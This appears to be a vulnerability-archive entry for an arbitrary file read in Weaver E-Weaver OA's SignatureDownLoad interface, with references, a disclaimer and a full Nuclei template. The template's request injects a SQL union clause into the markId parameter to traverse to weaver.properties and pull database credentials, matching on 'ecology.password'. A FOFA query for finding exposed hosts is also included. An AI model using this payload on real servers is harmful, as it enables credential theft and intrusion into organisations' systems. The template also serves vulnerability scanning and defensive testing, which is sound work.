---
title: 'weaver-signaturedownload-lfi: OA E-Weaver SignatureDownLoad - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: E Weaver Signature Down Load
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-signaturedownload-lfi.yaml
biupoc_url: https://poc.biu.life/ti/55jWXN1nOv__V-PVsV80VrspVIv2norosqoUa5E2Mj3ni3tH2-2tNJRWpPoftDk6AXS8_acGfcx_-ZpQCSlCHWOJRuWHNrbYRWqwsfmaGcYgNbUXwx8EV5pXP1PxRQ
references:
- https://github.com/coldrainh/nuclei-ByMyself/blob/main/Weaver-SignatureDownload-file-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Weaver-SignatureDownLoad-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Weaver%20SignatureDownLoad%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.hackjie.com/docs/3329.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-signaturedownload-lfi.yaml
- https://github.com/myh0st/scripts/blob/master/fanwei-eweaver-signaturedownload-fileread.py
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# weaver-signaturedownload-lfi: OA E-Weaver SignatureDownLoad - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/55jWXN1nOv__V-PVsV80VrspVIv2norosqoUa5E2Mj3ni3tH2-2tNJRWpPoftDk6AXS8_acGfcx_-ZpQCSlCHWOJRuWHNrbYRWqwsfmaGcYgNbUXwx8EV5pXP1PxRQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：E Weaver Signature Down Load
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in the E-Weaver SignatureDownLoad interface of Panwei OA. An attacker can read any file on the server through the vulnerability.

## PoC

```yaml
id: weaver-signaturedownload-lfi

info:
  name: OA E-Weaver SignatureDownLoad - Arbitrary File Read
  author: SleepingBag945
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in the E-Weaver SignatureDownLoad interface of Panwei OA. An attacker can read any file on the server through the vulnerability.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Weaver%20SignatureDownLoad%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cpe: cpe:2.3:a:weaver:e-cology:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: weaver
    product: e-cology
    fofa-query: app="泛微-E-Weaver"
  tags: ecology,weaver,oa,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/weaver/weaver.file.SignatureDownLoad?markId=0%20union%20select%20%27../ecology/WEB-INF/prop/weaver.properties%27"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "DriverClasses"
          - "ecology.password"
        condition: and

      - type: word
        part: header
        words:
          - "application/octet-stream"
          - "markPicture.jpg"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220311004c9aada4f59951b087abe03d4b4779e6968119714e266ce3cbfeb832511022077ad526211d3c1b01f7701c117b19ad2ba099e648a28703e44c842d8e705bacc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-signaturedownload-lfi-oa-e-weaver-signaturedownload-arbitrary-file-read.yaml`](../../pocs/2025/2025_weaver-signaturedownload-lfi-oa-e-weaver-signaturedownload-arbitrary-file-read.yaml)


## 参考链接

- https://github.com/coldrainh/nuclei-ByMyself/blob/main/Weaver-SignatureDownload-file-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Weaver-SignatureDownLoad-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Weaver%20SignatureDownLoad%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.hackjie.com/docs/3329.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-signaturedownload-lfi.yaml
- https://github.com/myh0st/scripts/blob/master/fanwei-eweaver-signaturedownload-fileread.py
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
